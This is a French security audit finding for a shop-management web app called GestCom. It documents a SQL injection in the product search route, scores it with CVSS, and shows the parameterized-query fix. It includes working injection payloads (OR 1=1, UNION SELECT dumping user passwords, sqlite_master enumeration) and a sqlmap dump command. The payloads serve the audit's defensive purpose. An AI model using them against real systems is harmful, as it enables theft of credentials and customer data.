# SEC-03 — Injection SQL dans la recherche de produits

Audit : Moh (issue #14) · Code concerné : Dia · Correction : Dia (issue #17)

**Résultat en une phrase :** dans la v1, un simple caissier connecté peut lire toute la base de données (mots de passe du patron, dettes des clients) en tapant une phrase spéciale dans le champ de recherche de produits. Score CVSS 3.1 : **6,5 (moyen)**, vecteur `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`.

| Élément | Valeur |
| --- | --- |
| Catégorie OWASP | A03:2021 Injection |
| Version vulnérable | tag `v1-vulnerable` (commit `d32a613`) |
| Fichier | `src/routes/produits.routes.js`, ligne 69 |
| Route | `GET /produits/recherche?q=…` |
| Compte nécessaire | n'importe quel compte, même caissier |
| Statut | **Corrigée** dans la v2 (commits `92d272e` test rouge, `5401b65` correction) |

## 1. Le code vulnérable

```js
// src/routes/produits.routes.js — v1, ligne 69
const sql = "SELECT * FROM produits WHERE nom LIKE '%" + q + "%' ORDER BY nom";
db.all(sql, ...)
```

Le texte saisi `q` est **collé** dans la requête SQL. Une apostrophe (`'`) ferme la chaîne de caractères, et tout ce qui suit est exécuté comme du code SQL.

## 2. Reproduction pas à pas

**Préparation (sur la v1) :**

```powershell
git checkout v1-vulnerable
npm install
npm run seed
npm run dev
```

Se connecter sur http://localhost:3000/auth/login avec le compte **caissier** `70000003` / `caisse123`.

**Étape 1 — Recherche normale (référence).** Taper `Riz` dans la recherche de produits.
→ 1 résultat : *Riz parfumé 25 kg*. Comportement normal.

**Étape 2 — Confirmer l'injection.** Taper :

```
zzz' OR 1=1--
```

→ **les 6 produits s'affichent**, alors qu'aucun ne contient « zzz ». La condition `OR 1=1` a été exécutée par la base : l'injection est confirmée.

**Étape 3 — Lire la table des utilisateurs.** Taper :

```
zzz' UNION SELECT id, telephone || ' / ' || mot_de_passe || ' / ' || role, nom, 0, 0, 0 FROM utilisateurs--
```

→ à la place des produits, l'application affiche **les téléphones, les mots de passe et les rôles de tous les comptes**, y compris l'admin :

| Produit (colonne détournée) | Catégorie |
| --- | --- |
| 70000001 / admin123 / admin | Moussa Traoré |
| 70000002 / gerant123 / gerant | Awa Diarra |
| 70000003 / caisse123 / caissier | Bakary Coulibaly |

**Étape 4 — Découvrir toutes les tables (clients, crédits…).** Taper :

```
zzz' UNION SELECT name, sql, type, 0, 0, 0 FROM sqlite_master WHERE type='table'--
```

→ la structure complète de la base s'affiche (tables `clients`, `credits`, `ventes`…). L'attaquant peut ensuite lire les noms, téléphones et dettes de tous les clients de la même façon.

**Étape 5 — Preuve automatique avec sqlmap** (outil d'audit, uniquement sur notre application locale) :

```bash
sqlmap -u "http://localhost:3000/produits/recherche?q=Riz" -p q \
  --cookie="connect.sid=<cookie de la session caissier>" \
  --dbms=SQLite --batch --level=2 --technique=BU \
  -T utilisateurs -C telephone,mot_de_passe,role --dump
```

→ sqlmap confirme deux techniques d'injection (booléenne et UNION sur 6 colonnes) et extrait la table `utilisateurs`. Sortie complète : [`rapports-outils/sqlmap-sec03-v1.txt`](rapports-outils/sqlmap-sec03-v1.txt).

## 3. Ce que l'attaque ne permet pas (vérifié)

Nous avons tenté de **modifier** la base avec une deuxième instruction :

```
zzz'; UPDATE produits SET prix_fcfa=1;--
```

→ **aucun prix n'a changé.** La fonction `db.all()` du pilote SQLite n'exécute que la première instruction SQL. L'injection permet donc de **lire** toute la base, mais pas de la modifier directement, ni de la rendre indisponible. Ce constat est pris en compte dans le score CVSS ci-dessous.

## 4. Impact pour le commerçant

- Un caissier (ou quelqu'un qui utilise son poste) obtient le **mot de passe du patron**, et donc ensuite tous les droits : changer les prix, supprimer des ventes, voir les rapports.
- Les **noms, téléphones et dettes de tous les clients** peuvent être copiés. C'est une violation de la loi malienne n°2013-015 sur les données personnelles.
- Comme beaucoup de commerçants réutilisent le même mot de passe ailleurs (Mobile Money, e-mail), la fuite peut dépasser GestCom.

## 5. Score CVSS 3.1

**Vecteur : `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` → score de base 6,5 (moyen)**

| Métrique | Valeur | Justification |
| --- | --- | --- |
| AV — Vecteur d'attaque | **N** (réseau) | L'attaque passe par une requête HTTP vers le serveur, depuis n'importe quel poste du réseau de la boutique |
| AC — Complexité | **L** (faible) | Une seule ligne tapée dans le champ de recherche ; aucune condition particulière |
| PR — Privilèges requis | **L** (faibles) | Il faut être connecté, mais le plus petit compte (caissier) suffit |
| UI — Interaction utilisateur | **N** (aucune) | Aucune autre personne n'a besoin de cliquer ou d'agir |
| S — Portée | **U** (inchangée) | L'attaque reste dans GestCom et sa base |
| C — Confidentialité | **H** (élevée) | Toute la base est lisible : mots de passe, clients, dettes, ventes |
| I — Intégrité | **N** (aucune) | Vérifié en section 3 : impossible de modifier la base par cette injection |
| A — Disponibilité | **N** (aucune) | L'application continue de fonctionner normalement |

Score vérifié avec le calculateur officiel du FIRST : https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N

> Remarque : le guide du projet proposait au départ `I:H` (score 8,1). Les tests de la section 3 ont montré que l'écriture est impossible. Nous retenons donc `I:N`, car le score doit refléter ce qui a été prouvé. La prise de contrôle du compte admin grâce au mot de passe volé est une conséquence en chaîne : elle est décrite dans l'impact, mais n'entre pas dans le score de base.

## 6. Correction et vérification

- **Cause :** le texte de l'utilisateur est mélangé au code SQL.
- **Correction (Dia, issue #17)** : requête paramétrée. La donnée ne peut plus jamais devenir du code.

```js
// v2 — src/routes/produits.routes.js
const produits = await all("SELECT * FROM produits WHERE nom LIKE ? ESCAPE '\\' ORDER BY nom", [motifLike(q)]);
```

`motifLike(q)` échappe aussi les caractères spéciaux `%` et `_` de LIKE : taper `%` cherche vraiment un « % » au lieu de tout afficher.

- **Test rouge puis vert** : `tests/securite/sec-03.test.js` (preuves dans `docs/preuves-tests/sec-03-rouge.txt` et `sec-03-vert.txt`).
- **Nouvelle attaque sur la v2** : les charges des étapes 2 et 3 affichent « Aucun produit », et sqlmap conclut que le paramètre `q` n'est pas injectable. Sortie complète : [`rapports-outils/sqlmap-sec03-v2.txt`](rapports-outils/sqlmap-sec03-v2.txt).
